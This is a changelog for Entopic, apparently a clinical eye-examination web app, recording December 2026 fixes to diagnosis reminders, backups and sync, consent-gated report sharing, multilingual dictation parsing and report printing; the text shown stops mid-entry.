# Changelog — Entopic

All notable changes are recorded here, newest first. Each entry says **what**
changed, **why**, and any **divergence** from `ARCHITECTURE.md` (which is a
strong hypothesis, not a contract — the code is the source of truth).

---

## 2026-12-22 — The diabetic reminder stays until the retina is seen (v1.19.14)

**Why:** "Diabetic patient — dilated fundus examination indicated" went away
after any entry on the Fundus step, even with Dilated set to No. The founder
decided that it stays.

**What (js/engine-inputs.js `engineRetinaSeen`, js/engine.js):**
- It clears when a fundus look is recorded with Dilated set to Yes, or when a
  retinal photograph or macular OCT of both eyes is recorded at the visit, typed
  or marked done on this visit's order.
- Drops alone, one eye, a test ordered but not done, another visit's test, and an
  RNFL or ganglion-cell OCT do not clear it.
- The panel updates as Dilated or the macular thickness is entered, not only on
  leaving the step.

## 2026-12-22 — No false "another window" warning on a new exam (v1.19.13)

**Why:** seen on the live app with one window open: a new or follow-up exam
said "Another window saved this visit while you had it open" the first time it
was saved, and kept a spare copy of the visit as a conflict. The save compares
the visit with the stamp this window last saw, and a visit made here never set
that stamp, so it still held the one from the exam before. Approved by the
founder, 2026-12-22.

**What:** `newPatient()`, `openPatient()` (`js/app.js`) and
`startFollowUpVisit()` (`js/ui-chart.js`) record the stamp when they make the
visit. A real save from a second window is still caught and still kept. Two
tests in `tests/concurrent-writers.test.js` fail without the change.

## 2026-12-22 — Backups are on for the live server (v1.19.12)

- **Migration 012 is on the live server**, confirmed by the founder. Its tables,
  policies and functions were compared with the tested copy and are the same,
  and a run-through as a clinic, an outsider and the owner behaved as in the
  tests; that run was undone, nothing of it is stored.
- A switch now reaches a device where nobody is signed in within the hour, not
  twelve, and Account and Admin ask the server each time they are opened
  (js/cloud-backup.js, js/ui-backups.js).

## 2026-12-22 — An archived visit never gains a diagnosis (v1.19.11)

- When an old visit moved to an archive file, the short entry left behind stored
  Entopic's first suggestion as the "leading impression" if the clinician had
  chosen none. It now stores the clinician's diagnosis only, and the suggestion
  under its own name. The chart never showed this field.

## 2026-12-22 — A full-width diagnosis box on a phone (v1.19.10)

- On a phone, the box for writing your own diagnosis was cut short beside its
  first button. It now takes the full width, with both buttons under it.

## 2026-12-22 — A medicine is never filed as an allergy from a spoken history (v1.19.9)

**Why:** found on the live app: "taking metformin for sugar, no allergies" put
"Metformin for diabetes mellitus, no known allergies" under Allergies. The
sorter splits a dictation at full stops and at cue words; a comma is neither,
and any piece holding an allergy word goes to Allergies first. A medicine
recorded as an allergy could mislead the next clinician.

**What (js/speech.js, js/speech-words.js):**
- "no allergies", "no drug allergies", "not allergic" and "NKDA" start a new
  piece, as "no known" and "allergic" already did.
- A piece ends without a trailing comma or a dangling "and has".
- A medicine for sugar ticks diabetes, as a thyroid medicine ticks thyroid.
- Hindi, Bengali and Assamese: "कोई एलर्जी नहीं", "কোনো অ্যালার্জি নেই" and
  "কোনো এলাৰ্জি নাই" read as "no known allergies"; "ले रहे हैं", "খাচ্ছেন" and
  "খাই আছে" read as "taking", and a "taking" said last goes with the medicine
  before it. Hindi and Bengali put metformin nowhere before (it fell into
  Medical history); it now goes to Medicines.
- `tests/speech.test.js` pins all four languages and three mixed sentences.

Still in the patient's script: a medicine name said in Hindi, Bengali or
Assamese is filed as said (for example "मेटफॉर्मिन"), not spelled in English.

---
## 2026-12-22 — The full record reads as one page (v1.19.8)

- The full record was a box that scrolled inside the page, so opening "Everything
  recorded" showed two lines at a time. It now takes the room it needs.
- A follow-up that so far holds only history copied from the last visit said
  "Nothing recorded in this visit" above that history. It now says that the main
  points are missing and the rest is below, and two visits on one day read "The
  same day", not "0 days later".
- The time a visit's history was copied is no longer listed as a finding.

## 2026-12-22 — The full record holds every field (v1.19.7)

**Why:** the founder asked for short reports at the next visit with every detail
kept. A look at a practice patient's chart showed that "Full record: every
visit, everything recorded" was a hand-picked list. History, corneal thickness,
pupil sizes, gonioscopy, binocular vision, lens grades, advice given and the
paediatric, low vision, contact lens and specialty pages were stored but never
shown. The view of a past visit left out as much, and it printed "Cornea: Clear,
AC cells: 0" for a visit where no slit lamp was done.

**What:**
- `visitFields()` in js/visit-history.js walks everything a visit holds and
  prints each value under the name its page uses, both eyes on one line. The
  view of a past visit is now this; in the full record it opens under each visit,
  below the main points.
- A prefilled normal word is printed only where the clinician confirmed it. A
  part left out says "Not recorded" or "Not assessed" with the reason.
- tests/visit-fields.test.js puts a mark in every field of a visit, one at a
  time, and fails if one does not come out, so a new field cannot be forgotten.
- Times in the full record are the clinic's own. They were printed in UTC, so a
  9 AM exam in India read 03:30.

## 2026-12-22 — A diagnosis typed but not added is kept (v1.19.6)

**Why:** since v1.16.0 a diagnosis or plan item in the clinician's own words is
typed in a box and added with a button or Enter. Going to the next step without
pressing it lost the words, and the report then said "No diagnosis recorded".

**What:** the words stay in the box when the page redraws, and leaving the step
or going home adds them as Enter would: as a diagnosis, or as a plan item. Words
already on the list are not added twice, and nothing carries over to another
patient. Checked in tests/clinician-dx.test.js.


## 2026-12-22 — The start page keeps your place on a slow connection (v1.19.5)

**Why:** on the live site over a slow connection, a reader who had scrolled down
the start page was sent back to its top when the app finished loading.

**What:** `startPageBoot` remembers where the reader was and puts them back. The
start page's demos now run in the replay sandbox (`_replayIsolated`), so an exam
that is open behind the page learns nothing from them.
## 2026-12-22 — One patient's suggestions never show beside the next (v1.19.4)

**Why:** a practice exam on the live app. A new, empty exam opened with "What
changed: dropped Acute Retinal Necrosis, it was marked urgent", which was about
the start page's demo. The same happened between two patients examined one after
the other: an open visit's data carries no id, so every patient shared one
history of the engine's runs.

**What:**
- "What changed" and the reasoning map belong to the open exam only. Opening
  another exam puts away what was worked out before; the visit's own saved list
  and alerts are untouched. Checked in tests/engine-diff.test.js.
- The side panel names findings in words ("near blur", not "near_blur") and
  says "check for" in place of "need", as the Diagnosis step already did.
- The Diagnosis step counts as done only when a diagnosis was chosen, not when
  one was suggested.
- A visitor without an account no longer reads "no exams are left unfinished"
  above a list of unfinished practice exams.

## 2026-12-22 — A visitor cannot restore a backup (v1.19.3)

**Why:** seen on the live page. "Look around without an account" showed the new
"Restore a copy" button, which replaces every record on the device.

**What:** a visitor sees what is copied and where, without the buttons, and
`cloudRestoreAllowed()` refuses them (js/cloud-backup.js, js/ui-backups.js).


## 2026-12-22 — Sign-in, Create account and home tidied (v1.19.2)

**Why:** the first look at the live 1.18.0 pages at laptop and phone size found
small faults: a screen opened part-way down when the one before it had been
scrolled, a stray blue link sat against the main button on the sign-in screen,
and the warning that a password cannot be reset was cut off inside its box.

**What:** every screen now opens at its top (`showPage` and `showView` in
`js/app.js`); the password warning is a line of its own under the box; "Display
Name" says what it is for; drop-down arrows, text-size buttons and the smaller
home buttons follow the new look; the grey strip under a short home page is gone.
The start page's last button promised a made-up patient and opened an empty
exam; it now opens a guided practice patient (`startPractice`). Its answer on
where records are kept now covers the server backups and the shared reports of
1.19.0.
## 2026-12-22 — The step list follows the exam (v1.19.1)

**Why:** a look at a practice patient's second visit on the live app. The exam
opened on step 1 with the step list still scrolled to its end, so the current
step was out of sight; "Continue" also walked off the bottom of the list. And
history copied from the last visit said only that it was copied, not what it
was, so the step had to be opened to find out.

**What:** the list scrolls to the current step when the step or the patient
changes and it is out of view, never while someone is scrolling. A copied step
shows its content first ("Diabetes Mellitus"), then "From last visit, not
confirmed". Checked in the unit tests and at phone and laptop size in the
browser checks.

## 2026-12-22 — Backups that can be restored, Admin switches, and shared reports (v1.19.0)

**Why:** the founder asked that each patient's whole organised report and the
backup files reach the owner, stay backed up with each user, and can be turned
on and off from Admin. Asked whether the reports they read should leave names
out, they answered "Include names". These are other clinics' patients, so a
clinic agrees first and its patients are told.

**Found, before adding anything:**
- **Creating a clinic online failed every time.** The app asked the server to
  return the row it had just made, and the server shows a clinic only to its
  members, of which there were none yet. No clinic existed on the server, so
  nothing had ever synced. The id is now made on the device.
- Scans and photos never reached the server: their storage bucket did not
  exist, the failure was not shown, and no other device could have fetched one.
- No backup file ever left a device by itself, and the automatic copies kept
  on the device had no way back in: no screen restored them.
- Records saved while signed out, before consent, or in a session that ended
  early waited until another record was saved. The first sync of a full clinic
  was one request, and one refused record blocked all the others.
- **A finished exam was not sent until the app was next opened.** Each visit has
  been saved under its own key since the visit store was split, and the sync did
  not listen to that key. A save made while another was in the air was also
  forgotten until the next one. Both found by the new browser test.
- Every start downloaded the whole clinic again, against a 5 GB monthly limit.
- Consent and key belonged to the device, not the clinic; a mistyped passphrase
  on a second device was accepted and locked its records apart.
- Archiving an old visit on one device replaced the complete visit on the
  server and every other device with the short stub.
- Every save after a sync marked the open patient as edited again.

**What:**
- **Backup files on the server (js/cloud-backup.js).** Daily per device when
  something changed: compressed, locked with the clinic's passphrase, uploaded,
  read back and compared. The newest five per device are kept. After a patient
  is erased, a new one is made and the older ones deleted.
- **Scans** go up one by one, locked, and open on the clinic's other devices.
- **Account, Backups and sharing (js/ui-backups.js)** for every role: each kind
  of copy, whether it is on, how fresh, and who can open it. Back up now.
  Restore from the server or from this device's automatic copies.
- **Admin, Backup and sync switches:** five, for every device, enforced by the
  server and logged. Only the founder's Google sign-in changes them.
- **Readable reports for the owner (js/cloud-owner.js).** Off to begin with.
  Sent only when the switch is on, the clinic's administrator agreed on screen,
  and that patient was given the notice since then and did not say no. Sealed on
  the clinic's device to the owner's key. Each opening is written down by the
  server, where the clinic sees it. Withdrawing deletes every copy at once.
- **Privacy notice, version 2026-12-22-draft:** says that backup files and scans
  are stored, locked, and, for a clinic that shares, who reads what and that
  the patient may say no. Registration asks for the notice again.
- The banner "No backup has left this device" now counts the checked file on the
  server, and goes as soon as one is made.
- **A patient's research answer** is now kept on their record too, so an answer
  or a withdrawal on one device holds on all.
- **Migration 012** (additive): switches and their log, private buckets, the
  backup list, agreements, sealed copies, the opening log. On the live
  server since 2026-12-22 (see v1.19.12); a server without it gets records only
  and the app says "Not set up on the server yet".

**Proof:** `tools/db/backup-restore.js` restores a made-up clinic of 120
patients onto a device with nothing and compares every part, scans byte by
byte; it and the migrations' 146 checks now run on GitHub with every push.
`tools/e2e/backups.js` does it with the buttons in a real browser.

**Budgets:** 145 to 148 scripts and 4 to 4.25 MB, reasons in
tests/boot-performance.test.js. **For a lawyer:** NEEDS_REVIEW.md. **Guide:**
docs/BACKUPS_AND_SHARING.md.

## 2026-12-22 — History that was only ticked is printed (v1.18.3)

**Why:** a practice exam on the live site, filled the way a clinician would. The
patient was ticked as having diabetes, and the report said nothing about it.

**What:**
- **Ticked history was printed nowhere.** The report, the letter, the SOAP note,
  the chart and the next-visit summary each picked a few typed fields. Ticks for
  medical, eye and family history, eye medicines and contact lenses were stored
  but not shown (the chart printed five of them as "DM, HTN"). All of them now
  read `historyLines()` / `historyParts()` in `js/visit-history.js`. A tick the
  typed text already says is not repeated, unless that text denies something.
- **An allergy could be missing after a dictation.** The write-up is made on the
  complaint step, so what was entered on later steps was not in it. It is written
  fresh for print; an edited one keeps its words, with what it lacks added below.
- History copied from the last visit and not yet confirmed says so in print.
- The referral letter gives the history when no complaint was typed. The SOAP
  note has a history at all. A teaching case still holds none, because typed
  history can name people.
- The next-visit summary shows **Eye history** and eye medicines.
- **Diagnosis step:** the evidence under a suggestion is in words ("near blur,
  over 40"), not the engine's names.
- **Looking around without an account:** a finished practice exam vanished from
  the Patients list. It is listed now.
- **A visitor saw the patients saved on that device**, by name in the list, the
  due-back list and the Investigations queue, and could download them (Records
  CSV, Export). Those read `visiblePatients()` now: practice records only. What a
  new account on the same device may see is in NEEDS_REVIEW for the founder.

**Tests:** `tests/clinician-dx.test.js` (4 new), `tests/practice-clear.test.js`.

## 2026-12-21 — Solid red in the step list means urgent (v1.18.2)

**Why:** a diabetic patient with no findings had the same solid red "!" beside
Fundus as a patient with a relative afferent pupillary defect has beside
Pupils. The first is a reminder to dilate; the side panel already drew it in
grey. A red mark that is not urgent teaches people to pass over the ones that
are.

**What:** the step list follows the alert's own level: solid red for urgent, an
outlined "!" for a reminder. Every alert still shows. Nothing in the engine or
its alerts changed (`js/ui-sidebar.js`, `.sb-alert.soft`).

## 2026-12-21 — The step list no longer cuts what is still needed (v1.18.1)

**Why:** a last look at the live exam pages at phone and laptop size. "Not yet:
size and reactions" lost its end in the narrow step list, which is the very
part that says whether a step has to be opened again. The refraction boxes
stood edge to edge.

**What:** each line under a step's name may run to two lines; refraction boxes
have a small gap. Styles only (`css/entopic.css`, exam screens block).

## 2026-12-21 — A new start page, sign-in and home (v1.18.0)

**Why:** founder, 2026-12-21: the website and first pages "feels plain AI slop";
wanted plain bold Arial, two muted colours and one bold one, the features shown
and interactive, Google sign-in from the first page on, "top notch" visuals for
distribution, and nothing on show that helps someone copy or misuse the app.

**What:**
- **Start page** (`#pgWelcome`, `css/start.css`, `js/start-page.js`). One idea,
  the examiner's penlight. People swing the light between two drawn eyes and see
  a relative afferent pupillary defect; mark ten findings on a red eye and watch
  the list change; play a history in English, Hindi, Bengali or Assamese into the
  record; open any of the 22 steps. None of it is a mock-up: the list is the
  engine running on the page, the history is the voice code, the screens are the
  exam's own page functions on one made-up patient. The swipeable tour, the
  gradients, the example cards and the scroll effects are gone.
- It loads before the clinical files, so it answers at once on a slow
  connection; a press that needs the app is kept until the app is up. A device
  with no account no longer flashes the sign-in form first.
- **Left out on purpose:** scores and percentages, rules, limits, how many
  conditions are signed off, admin and server words. A test holds the page to it.
- **Sign-in and Create account** in the same look, with Continue with Google on
  both. "Admin sign-in" is a small link under the form.
- **Home:** the chosen tab and the main button are the yellow ones, figures are
  large, boxes are rules, and card titles lost their emoji.
- **For sharing:** a new app icon (a pupil in the light), a picture and text for
  when the link is shared, a page description.
- `js/ui-a11y.js` gave its introduction code to `js/start-page.js` (145 scripts;
  the budget in `tests/boot-performance.test.js` says why).

**Tests:** `tests/start-page.test.js`. Two timing-dependent waits in
`tests/google-signin.test.js` now wait for the answer.
## 2026-12-21 — The exam header fits a phone (v1.17.6)

**Why:** seen while checking the exam marks at phone width. With "✓ Normal" and
"⊘ Not assessed" in the header, the patient's name was squeezed out and
"← Home" ran off the edge.

**What:** at 640px and narrower the header holds the patient, "Advisory Only",
the engine and "← Home". The two whole-step buttons stand in the state bar under
the step's title. Wider screens are unchanged. `tools/e2e/exam-marks.js` now
checks that all of these are on the screen at both sizes.

---

## 2026-12-21 — A missing part is never silent; a save survives a closed page (v1.17.5)

**Why:** two faults met while checking 1.17.3 on the live link.

**Conditions missing without a word.** One load came up with 796 conditions
instead of 818: `knowledge/retina.js` had not arrived, and `knowledge/loader.js`
skips a domain that is not there. Its 22 core retinal conditions were absent from the
suggestions and from the conditions that raise urgent alerts, and the screen
looked normal.
- A small script in `index.html` hears any script or stylesheet that fails,
  reloads the page twice at most as it opens, and then says in red on every
  screen that suggestions and urgent alerts may be missing conditions.
- `sw.js`: when the host answers "busy" (429 or 5xx) for a file, it is asked
  once more and then the copy from the last good load is used. The error answer
  used to be handed to the page as if it were the file.

**A completed visit could come back unsaved.** Browser check
`patient-journey.js` failed in 3 of 11 runs: a visit completed an instant before
a reload was lost. The write had been handed to the browser but not committed,
and an uncommitted write goes with the page. `js/record-store.js` now commits at
once, and a page that is closing no longer waits for an earlier write first.

**Tests:** tools/e2e/delivery.js serves the app with files missing, with an old
page beside new scripts, and with 24 saves each followed at once by a reload.

---

## 2026-12-21 — Exam marks: values name the eye (v1.17.4)

**Why:** second look at the live pages with a practice record.

**What:**
- The step list wrote acuity as "6/9 / 6/18" and one-eye pressure as "16 / –".
  Values now name the eye: "OD 6/9, OS 6/18", "OD 16 mmHg".
- "Not assessed" and its reason have a line each; together they were cut off.
- Refraction boxes sat to the left of their centred column headings and "Base"
  was cut short. Each box now fills its column under its heading.
- A starting value is recognised on boxes that save on change as well as on
  input (`ssPathOf()`).

---

## 2026-12-21 — What a look at the live report and letter found (v1.17.3)

**Why:** a practice patient taken through the whole exam on the live link, to
see the report, the letter and the next-visit summary as a clinician does.

**The page after a release.** Checking 1.16.0 on the live link minutes after it was published, the
Diagnosis step did not open ("dxChoiceCard is not defined"). The web host had
handed out the previous page beside the new scripts, so the new file's script
tag was missing. The service worker already asks for current files (v1.14.0),
but the host keeps copies of its own for some minutes.

- `index.html` carries its version (`<meta name="entopic-version">`, written by
  `node tools/sync-docs.js`, pinned by tests/docs.test.js). When it is not the
  scripts' version, js/build-info.js fetches the page again as it opens, under
  an address the host has no copy of, once for each version, keeping any
  invitation code in the address. Nothing can have been typed by then. Offline
  and opened from a folder, nothing happens.

**The documents (js/ui-report.js).**
- **A referral letter stated "Urgency: Routine" when nobody had chosen an
  urgency**, beside a pressure of 48 mmHg. It now says "not stated".
- Corneal thickness entered beside the IOP was stored but not printed.
- The history repeated the complaint in other words ("HPI: Presents with...")
  when the complaint box was its only source. Dictated, asked, ticked or edited
  history prints as before.
- Dates on the report, prescription and letter name the month, so 05/06 cannot
  be read as either May or June.

**Visits that could never be completed.** "Complete Visit" was only on a
printable prescription, so a visit with no refraction (an emergency, a pressure
check) stayed open for good: no summary next time, and the chart could only
reopen it, putting the next visit's findings into the old exam. The
prescription page now completes a visit without one, and the chart offers to
complete an exam left open on an earlier day, or continue it.

**Anyone changing the version:** run `node tools/sync-docs.js` as before; it now
updates index.html too.

---

## 2026-12-21 — Exam marks: five corrections from the live check (v1.17.2)

**Why:** v1.17.0 was checked on the live site with a practice record, at laptop
and phone size.

**What:**
- Voice typing, smart intake and practice cases redraw only the step list, so
  the list said "recorded" while the open page still said "Not recorded".
  `renderSidebar()` now also brings the open page's marks up to date
  (`sectionUiKeepUp()`), and only while that page is still the current step's.
- The step list wrote "Not yet: size and reactions · RAPD OS", which reads as
  if the RAPD test were still to do. The result and what is missing now have a
  line each.
- Boxes that hold only a starting value (GAT, 90D, vertex distance) were drawn
  as if the clinician had chosen them. They are dashed until the step has an
  entry, and the page says what dashed means.
- "Suggested next" keeps an examined step in its list until Continue is
  pressed. It now carries the examined mark; no suggestion is hidden.
- The prescription table was wider than a phone screen. Found by the new
  browser check, `tools/e2e/exam-marks.js`.

---

## 2026-12-21 — Eight new conditions flagged urgent (v1.17.1, KB 1.19.3)

**Why:** decision 1 of the clinic-expansion review (NEEDS_REVIEW.md). The
founder chose "All 8": four eyelid and tear-sac cancers, conjunctival Kaposi
sarcoma and three CNV-type macular conditions were listed without an urgent
flag, unlike their neighbours eyelid basal cell carcinoma and wet AMD.

**What:**
- `knowledge/expansion.js`: `"urgent": true` on Eyelid Squamous Cell Carcinoma,
  Merkel Cell Carcinoma of the Eyelid, Kaposi Sarcoma of the Eyelid, Lacrimal
  Sac Tumour, Conjunctival Kaposi Sarcoma, Polypoidal Choroidal Vasculopathy,
  Retinal Angiomatous Proliferation (Type 3 MNV) and Myopic Choroidal
  Neovascularisation. On its own picture, and on its required finding alone,
  each now leads the list marked URGENT and raises its own urgent banner
  (each required finding is distinctive, so the partial-match rule lets it
  through). The clinic expansion now has 74 urgent entries (was 66).
- Routes are unchanged (`surface`, `retina`), so the three CNV types still
  prompt a dilated fundus exam.
- `knowledge/verified.js`: the eight 2026-12-16 sign-offs no longer matched
  the content and were removed, so the entries are back in the review queue
  for the founder to re-sign.
- `docs/CLINIC_EXPANSION_2026-12-15.md`: urgent column and counts updated.

---

## 2026-12-21 — What was examined, readable without opening the step (v1.17.0)

**Why:** the founder asked for the assessed sections of the 22-step exam to be
highlighted, so nobody opens a step again just to check it, and for main
headings and important boxes to stand out on every exam page.

**What was wrong underneath.** The tick in the step list came from
`stepHasData()`, which was wrong both ways. History copied from the last visit
and a diagnosis step holding only the engine's suggestions were ticked, though
nobody had done them. "✓ Normal" on the slit lamp or motility left no trace, so
the report said "no record either way" about an examined section. And a new
visit starts with slit lamp, pupils, motility, fundus and Amsler already
reading "WNL", "Brisk", "Full", "Clear".

**What:**
- **js/section-status.js: the evidence model.** `EXAM_BLOCKS` lists the parts
  of each step, per eye where that applies. A part counts as examined only on
  something the clinician did: a value that differs from `blankVisit()`, or an
  explicit "normal". New defaults are covered automatically. States: examined,
  part done (naming what is missing, e.g. "OS" or "rest of OD"), not assessed
  with its reason, copied from last visit, and nothing yet; findings are marked
  separately. No new clinical cut-offs: a number is never judged here.
- **Step list (js/ui-sidebar.js).** Each row shows the state and the recorded
  value in a few words ("15 / 17 mmHg", "1 finding: Hypopyon (OD)"), what is
  still missing, and a red "!" while an alert belongs to that step, done or
  not. "Next to do" jumps to the first unfinished step. On a phone the same
  list opens as a drawer from the step bar.
- **On each page (js/ui-section-status.js).** A bar under the title gives the
  step's state and its parts; each heading carries its own mark; prefilled
  boxes are dashed until "Confirm normal" (one part) or "✓ Normal" (the step).
  Confirming writes no values. History steps gain "Asked, nothing to report";
  copied history gains "Still correct today" (`confirmCarried()` existed and
  nothing called it, so copied history had never been shown as copied).
- **Headings and key boxes.** Numbered titles, banded headings, and a heavier
  frame on the boxes the urgent alerts, safety checks and report rest on
  (`EXAM_KEY_BOXES`, the founder's to change). Every state has its own shape
  and words as well as its colour. Urgent alerts are solid red, and nothing
  else is.
- **Report.** The completeness block now names sections assessed in part.
- **"Not assessed"** can no longer be set over pupil sizes, a TBUT or a typed
  finding, which `stepHasData()` did not see.

**Not changed:** the engine reads none of this, and `V.completed`, which it
does read, is left as it was. The prefilled words themselves are still what the
engine reads; whether those boxes should start empty is still the founder's
open question. "✓ Normal" still writes 6/6, 15 mmHg and C/D 0.3 (Safety
Register CS-01); the page now says such a number was filled, not measured.

**Tests:** tests/exam-marks.test.js (26) runs the real data model, with the
prefilled-default case and a reopened visit from an older build.
tools/e2e/exam-marks.js checks all 22 steps at phone and laptop width.

---

## 2026-12-21 — Only what the clinician chose is printed; a next-visit summary (v1.16.0)

**Why:** the founder found conditions on the Examination Report that Entopic
had only suggested and nobody had selected, and asked for select, edit and
delete, and for practitioner reports organised for the next visit: short to
read, with everything still stored for research.

**Found:** the report always printed the engine's top five, and the referral
letter its top three, whether or not anything was chosen. The label
"advisory" did not change how a reader takes a condition named on a patient's
report. The same list stood in for a diagnosis in the SOAP note, the chart
("Leading impression"), the audit line written when a visit is completed, the
practice lists and their CSV, and the records export. The ICD-10 step's eye
boxes were connected to nothing. The report sat in a box 500px high, which a
printer would also have cut, and left out gonioscopy, fields, corneal
thickness, colour vision and the advice given even when they were recorded.

**What:**
- **The clinician's choices (new js/clinician-dx.js; script budget 143 to
  144, reason in tests/boot-performance.test.js).** `V.dx_items` holds what
  the clinician chose or wrote: wording, diagnosis or differential, eye, the
  suggestion it came from, and a code if they accepted one. `V.dx_removed`
  keeps what they deleted, so it can be put back. `V.final_dx` stays as the
  one-line version that search, archive, audit and older builds read. The
  engine writes none of these. `V.dxList` and `engine_provenance` are stored
  with the visit as before.
- **Diagnosis step:** a box headed "Diagnosis for the report" shows exactly
  what will be printed. Each suggestion has "＋ Diagnosis" and
  "＋ Differential". The last visit's diagnosis is offered, never carried in.
- **Plan step:** one line per item, with edit, delete, put back and common
  items that toggle. Items are the lines of `plan.mgmt`, so no field was added
  and old plans read as they were.
- **Coding step:** codes belong to the chosen diagnoses, and only a code in
  the box prints.
- **Report and letter:** diagnosis and plan first, then history, one findings
  table for both eyes, refraction, and what was not assessed. With nothing
  chosen they say "No diagnosis recorded". The SOAP note follows the same
  rule; a de-identified teaching case still shows the engine's list, named as
  the engine's.
- **Urgent signs:** alerts are untouched. On the Diagnosis and Report steps,
  urgent suggestions that are not in the report are listed on the screen for
  as long as that is so, with no way to dismiss them. They do not print.
- **Next-visit summary (js/visit-history.js nextVisitSummary, js/ui-chart.js):**
  on the chart and, closed to one line, at the start of a follow-up. It holds
  the diagnosis, the plan, what is still open, allergies, conditions and
  medicines, and the last three visits' numbers side by side. It selects from
  the record and adds nothing. "Open that visit" and "Full record" give the
  rest; the full record is now closed until opened, and what Entopic suggested
  sits inside it under its own heading.
- **Old visits:** a typed diagnosis is kept word for word; stored suggestions
  stay suggestions. If an older build edits a visit, its text wins.
- **Records CSV:** new columns diagnosis, differential, diagnosis_codes;
  leading_impression and icd10 are now suggested_by_entopic and suggested_icd10.
- Styles in css/record.css, using only the names in css/entopic.css.
  tools/sync-docs.js now fails when it cannot find the header it updates.

**Tests:** tests/clinician-dx.test.js (16), tools/e2e/clinician-decision.js
rewritten to choose, edit, delete and restore with the real buttons.

**For the founder:** what belongs in the next-visit summary is a clinical
judgement; the choices made are in NEEDS_REVIEW.md. The research corpus still
records only the engine's list, because the patient's consent wording names
that and not the clinician's diagnosis.

---

## 2026-12-21 — Arial, three colours, and a Google button that is always there (v1.15.0)

**Why:** the founder could not find the Google sign-in, and asked for plain,
bold, Arial-like letters and two complementary muted colours with one bold
contrasting one, keeping Entopic's look.

**What:**
- **Google sign-in (js/google-signin.js, index.html).** The button hid itself
  until the server reported Google switched on, so it was nowhere to be found.
  It is now always shown. A press asks the server; if Google is off or there is
  no connection, a line under the button says so and offers an account on the
  device. On a device with no accounts, coming back from Google left the person
  on the first page with the two set-up questions hidden behind it; the return
  now opens the sign-in screen.
- **Typeface.** Arial, regular and bold, for everything (`--body`; `--disp` and
  `--mono` point to it). DM Sans, Fraunces and JetBrains Mono are gone, and with
  them the two Google font hosts from the page and its Content-Security-Policy:
  nothing is downloaded, and nothing looks different offline. Small labels are
  in sentence case instead of tracked capitals.
- **Legibility.** The base size is 15px (was 14px). The type scale ran from
  .42rem (5.9px) to 1rem; it now runs from .74rem (11px) to 1rem. About 700
  sizes written inline in js/ are put on the same scale by rules at the end of
  css/entopic.css, so no screen file had to change. Text greys are 5:1 or better
  on white (`--sv` was 2.8:1), and boxes you type in have a 3:1 edge.
- **Colour (css/entopic.css `:root`).** `--slate-*` (hue 196) and `--iris-*`
  (hue 16) are exact opposites and lie on the blue–yellow axis, which people
  with red–green colour deficiency still tell apart. `--light` #ffd21a, the
  penlight, is the bold one: a fill with black on it, never text. Screens use
  the meaning names: `--here`, `--done`, `--note`, `--urgent`. Red stays for
  urgent signs only.

**Checked:** contrast ratios computed for every pair named above (WCAG 2.2
formula).

---
## 2026-12-21 — Leukocoria alert wording confirmed (v1.14.3)

**Why:** first of the open items in NEEDS_REVIEW.md, decided by the founder.
**What:** the urgent alert now reads "Leukocoria (white pupil reflex) — URGENT
referral to paediatric ophthalmology within 2 weeks; phone the eye unit. Rule
out retinoblastoma first; also congenital cataract, Coats disease, persistent
fetal vasculature, retinopathy of prematurity". Source: CHECT's leaflet for
opticians, citing NICE NG12. Still urgent and un-suppressible;
tests/red-flag-wording.test.js pins the new text.

---

## 2026-12-21 — Whole-repository check: a page crash and typed-complaint gaps (v1.14.2)

**Why:** the founder asked what is still pending across the repository and
whether every part works with the rest. The browser checks (XSS sweep, red
flags on screen, output, the e2e journeys) had not run since 2026-12-14,
because the development containers lost Chromium. They now run on GitHub
(`.github/workflows/browser-checks.yml`), and their first run found the faults
below.

**What:**
- **Complaint step crashed the page on desktop Chromium.** Drawing the chief
  complaint step called `SpeechRecognition.available({ processLocally: true })`
  through speechLangPicker() and speechSetLang(). On GitHub's Linux Chromium
  that call alone kills the page (measured with a probe: a blank page crashes
  on it; the step opens with it removed). Four journeys died there. The check
  now runs only on Android, and only when a dictation starts, where Android
  users have dictated without trouble. Pinned in tests/speech-record.test.js.
- **Typed complaints (js/engine-inputs.js).** "reduced vision", "decreased
  vision", "poor eyesight" and "can't see properly" emitted nothing; they now
  emit reduced_vision. "haloes" (with an e) is read as halos. Nausea and
  vomiting emit vomiting (acute angle closure). "Stringy discharge" was read
  as pus; stringy or mucoid discharge now emits stringy_mucus, and pus,
  gunk, or thick, yellow or green discharge still emits purulent_discharge.
  Voice already mapped these (js/speech-words.js); the typed path now agrees.
  tests/complaint-words.test.js. All golden vignettes and the engine
  consistency ratchet still pass; clinical and attack stress suites hold.
- **Database check covers Google sign-in.** tools/db/supabase-shim.sql gains
  auth.identities, so 011 applies in verify-migrations, with six founder
  checks: 85 held, 0 broke on PostgreSQL 16.
- **Stale e2e assertions.** The patient journey's offline check now allows
  the three anonymous reads the built-in server needs (Google on?, Sarvam set
  up?, newer KB?) and still fails on any write or other host. The competency
  journey no longer expects a "coming soon" note that the online classes
  (v1.10.0) made untrue.
- **Docs.** NEEDS_REVIEW marks migration 006 done (applied 2026-12-15);
  CONTINUE_HERE.md has a current-state section for 2026-12-21.

---

## 2026-12-21 — Integration audit before the keys go in (v1.14.1)

**Why:** the founder asked for every setup left waiting on his settings (the
Anthropic and Sarvam keys on Entopic's server, Google sign-in) to be checked
end to end before he switches them on. The server side is in order: both voice
functions are deployed as in the repo, their CORS and checks answered the live
app and a real phone with 200 in the server logs, migrations 001 to 011 are
applied, the founder row exists, and the security advisor lists only the
intended functions. Five faults were in the app.

**What:**
- **Invite links (live fault since 1.14.0).** The Google return check ran on
  any address with `?code=`, which class and clinic invites also carry
  (`?join=class&code=…`). It removed the invite from the address bar before
  inviteCapture could read it and said "Google sign-in started in another
  tab". gsiHandleReturn() now leaves any address with `join=` alone.
- **Founder and Continue with Google.** The founder's ordinary Google sign-in
  opened the Admin panel, so he had no clinician account through Google. The
  panel now opens only from "Sign in as admin with Google", and the founder
  check is asked only then.
- **Return address.** Google now returns to the app's folder without
  `index.html`, so one Redirect URL in Supabase covers both ways of opening it.
- **Voice functions and an expired sign-in.** transcribe-voice and
  organise-voice were called with the person's sign-in token when one was
  held. Those tokens last an hour and the voice code never renews them, so an
  hour after a Google sign-in the server would refuse every call: Sarvam would
  hand over to the phone's voice typing and AI sorting would quietly stop.
  Neither function needs the person's identity, so both are now called with
  the public key.
- **Renewing a sign-in.** cloudRefreshToken() sent the expired token as the
  bearer; it now sends the public key, as supabase-js does.
- **Sarvam level meter.** The audio context that finds the speaker's pauses was
  made after the microphone prompt, outside the tap. Safari, and Chrome without
  an earlier tap, can leave such a context silent; a silent meter hears no
  speech, so no piece would ever be sent. It is now made inside the Voice tap
